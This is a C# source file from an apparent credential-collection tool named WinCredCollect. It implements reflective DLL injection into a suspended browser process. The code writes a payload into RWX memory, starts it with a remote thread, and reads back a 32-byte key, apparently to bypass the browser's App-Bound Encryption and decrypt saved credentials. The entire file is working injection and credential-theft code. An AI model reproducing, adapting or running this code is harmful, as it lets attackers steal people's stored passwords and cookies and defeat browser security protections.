using System;
using System.ComponentModel;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using WinCredCollect.Core;
using WinCredCollect.Native;

namespace WinCredCollect.Crypto.Abe
{
    /// <summary>
    /// Reflective DLL injection into a suspended browser process (HackBrowserData RFC-010).
    /// Requires embedded abe_extractor_amd64.bin built from native/abe_extractor.
    /// </summary>
    public static class ReflectiveInjector
    {
        private const int MarkerOffset = 0x28;
        private const int KeyStatusOffset = 0x29;
        private const byte KeyStatusReady = 0x01;
        private const int KeyOffset = 0x40;
        private const int KeyLen = 32;
        private const int ImpLoadLibraryA = 0x40;
        private const int ImpGetProcAddress = 0x48;
        private const int ImpVirtualAlloc = 0x50;
        private const int ImpVirtualProtect = 0x58;
        private const int ImpNtFlushIC = 0x60;
        private const string ExportName = "Bootstrap";
        private static readonly TimeSpan DefaultWait = TimeSpan.FromSeconds(30);
        private const uint CREATE_SUSPENDED = 0x00000004;
        private static readonly object _envLock = new object();

        public static byte[] Inject(string exePath, byte[] payload, string encKeyB64)
        {
            if (string.IsNullOrEmpty(exePath)) throw new ArgumentException("exePath");
            if (payload == null || payload.Length == 0) throw new ArgumentException("payload");

            uint loaderOff = PeHelper.FindExportFileOffset(payload, ExportName);
            byte[] patched = PatchImports(payload);

            string prev;
            lock (_envLock)
            {
                prev = Environment.GetEnvironmentVariable("HBD_ABE_ENC_B64");
                Environment.SetEnvironmentVariable("HBD_ABE_ENC_B64", encKeyB64);
            }
            string udd = null;
            IntPtr hProcess = IntPtr.Zero, hThread = IntPtr.Zero;
            try
            {
                udd = Path.Combine(Path.GetTempPath(), "wcc-inj-" + Guid.NewGuid().ToString("N"));
                Directory.CreateDirectory(udd);
                var cmd = "\"" + exePath + "\" --user-data-dir=\"" + udd + "\"";

                var si = new STARTUPINFO();
                si.cb = Marshal.SizeOf(si);
                PROCESS_INFORMATION pi;
                if (!CreateProcessW(exePath, new StringBuilder(cmd), IntPtr.Zero, IntPtr.Zero, false,
                    CREATE_SUSPENDED, IntPtr.Zero, null, ref si, out pi))
                    throw new Win32Exception(Marshal.GetLastWin32Error(), "CreateProcess");

                hProcess = pi.hProcess;
                hThread = pi.hThread;

                IntPtr remote = VirtualAllocEx(hProcess, IntPtr.Zero, (UIntPtr)patched.Length,
                    0x1000 | 0x2000, 0x40);
                if (remote == IntPtr.Zero)
                    throw new Win32Exception(Marshal.GetLastWin32Error(), "VirtualAllocEx");

                int written;
                if (!WriteProcessMemory(hProcess, remote, patched, patched.Length, out written) || written != patched.Length)
                    throw new Win32Exception(Marshal.GetLastWin32Error(), "WriteProcessMemory");

                uint resumeResult = ResumeThread(hThread);
                if (resumeResult == 0xFFFFFFFF)
                    throw new Win32Exception(Marshal.GetLastWin32Error(), "ResumeThread");
                Thread.Sleep(500);

                IntPtr entry = IntPtr.Add(remote, (int)loaderOff);
                IntPtr remoteThread = CreateRemoteThread(hProcess, IntPtr.Zero, IntPtr.Zero, entry, IntPtr.Zero, 0, IntPtr.Zero);
                if (remoteThread == IntPtr.Zero)
                    throw new Win32Exception(Marshal.GetLastWin32Error(), "CreateRemoteThread");

                uint wait = WaitForSingleObject(remoteThread, (uint)DefaultWait.TotalMilliseconds);
                CloseHandle(remoteThread);
                if (wait == 0x00000102) // WAIT_TIMEOUT
                    throw new TimeoutException("ABE Bootstrap timed out");

                byte[] hdr = new byte[12];
                int read;
                if (!ReadProcessMemory(hProcess, IntPtr.Add(remote, MarkerOffset), hdr, hdr.Length, out read))
                    throw new Win32Exception(Marshal.GetLastWin32Error(), "ReadProcessMemory header");

                byte status = hdr[1];
                if (status != KeyStatusReady)
                {
                    uint hr = BitConverter.ToUInt32(hdr, 4);
                    throw new InvalidOperationException(string.Format(
                        "payload did not publish key (marker=0x{0:X2} status=0x{1:X2} err=0x{2:X2} hr=0x{3:X8})",
                        hdr[0], status, hdr[2], hr));
                }

                byte[] key = new byte[KeyLen];
                if (!ReadProcessMemory(hProcess, IntPtr.Add(remote, KeyOffset), key, KeyLen, out read) || read != KeyLen)
                    throw new Win32Exception(Marshal.GetLastWin32Error(), "ReadProcessMemory key");
                return key;
            }
            finally
            {
                lock (_envLock)
                {
                    if (prev != null) Environment.SetEnvironmentVariable("HBD_ABE_ENC_B64", prev);
                    else Environment.SetEnvironmentVariable("HBD_ABE_ENC_B64", null);
                }

                if (hProcess != IntPtr.Zero)
                {
                    TerminateProcess(hProcess, 0);
                    WaitForSingleObject(hProcess, 2000);
                    CloseHandle(hProcess);
                }
                if (hThread != IntPtr.Zero) CloseHandle(hThread);
                if (udd != null)
                {
                    try { Directory.Delete(udd, true); } catch { /* ignore */ }
                }
            }
        }

        private static byte[] PatchImports(byte[] payload)
        {
            if (payload.Length < ImpNtFlushIC + 8)
                throw new InvalidOperationException("payload too small");

            var patched = new byte[payload.Length];
            Buffer.BlockCopy(payload, 0, patched, 0, payload.Length);

            WriteU64(patched, ImpLoadLibraryA, GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA"));
            WriteU64(patched, ImpGetProcAddress, GetProcAddress(GetModuleHandle("kernel32.dll"), "GetProcAddress"));
            WriteU64(patched, ImpVirtualAlloc, GetProcAddress(GetModuleHandle("kernel32.dll"), "VirtualAlloc"));
            WriteU64(patched, ImpVirtualProtect, GetProcAddress(GetModuleHandle("kernel32.dll"), "VirtualProtect"));
            WriteU64(patched, ImpNtFlushIC, GetProcAddress(GetModuleHandle("ntdll.dll"), "NtFlushInstructionCache"));
            return patched;
        }

        private static void WriteU64(byte[] buf, int off, IntPtr addr)
        {
            var v = unchecked((ulong)addr.ToInt64());
            buf[off] = (byte)v;
            buf[off + 1] = (byte)(v >> 8);
            buf[off + 2] = (byte)(v >> 16);
            buf[off + 3] = (byte)(v >> 24);
            buf[off + 4] = (byte)(v >> 32);
            buf[off + 5] = (byte)(v >> 40);
            buf[off + 6] = (byte)(v >> 48);
            buf[off + 7] = (byte)(v >> 56);
        }

        #region Win32

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct STARTUPINFO
        {
            public int cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public int dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
            public short wShowWindow, cbReserved2;
            public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct PROCESS_INFORMATION
        {
            public IntPtr hProcess, hThread;
            public int dwProcessId, dwThreadId;
        }

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern bool CreateProcessW(string lpApplicationName, StringBuilder lpCommandLine,
            IntPtr lpProcessAttributes, IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags,
            IntPtr lpEnvironment, string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out int lpNumberOfBytesWritten);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int dwSize, out int lpNumberOfBytesRead);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint ResumeThread(IntPtr hThread);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, IntPtr dwStackSize,
            IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool TerminateProcess(IntPtr hProcess, uint uExitCode);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr GetModuleHandle(string lpModuleName);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

        #endregion
    }
}
